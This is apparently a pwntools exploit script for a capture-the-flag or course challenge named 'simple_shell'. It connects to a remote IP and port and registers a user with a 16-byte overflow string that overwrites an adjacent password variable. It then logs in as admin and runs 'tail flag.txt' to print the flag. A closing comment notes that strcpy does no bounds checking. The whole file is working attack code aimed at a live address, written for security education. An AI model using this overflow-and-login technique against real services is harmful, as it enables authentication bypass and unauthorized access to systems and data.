#!/usr/bin/env python3
import sys

from pwn import *

context.log_level = 'error'
conn = remote('140.113.207.245', 30172)
# conn = process('./spec/project4/simple_shell/simple_shell')
context.log_level = 'debug'

conn.sendlineafter(b'> ', b'2')
conn.sendlineafter(b'> ', b'a' * 16+ b'abc')
conn.sendlineafter(b'> ', b'whatever')

conn.sendlineafter(b'> ', b'1')
conn.sendlineafter(b'> ', b'admin')
conn.sendlineafter(b'> ', b'abc')

conn.sendlineafter(b'> ', b'3')
conn.sendlineafter(b'> ', b' tail flag.txt')

res = conn.recvline().decode("utf-8")
print(res, end="")

found_flag = False
for line in res.split('\n'):
    if "FLAG{" in line:
        print(line.strip())
        found_flag = True
        break
if not found_flag:
    print("[-] Failed to catch the flag. Check the overflow value.", file=sys.stderr)

# strcpy() 不做邊界檢查，一旦來源長度超過 16，就會覆蓋後方變數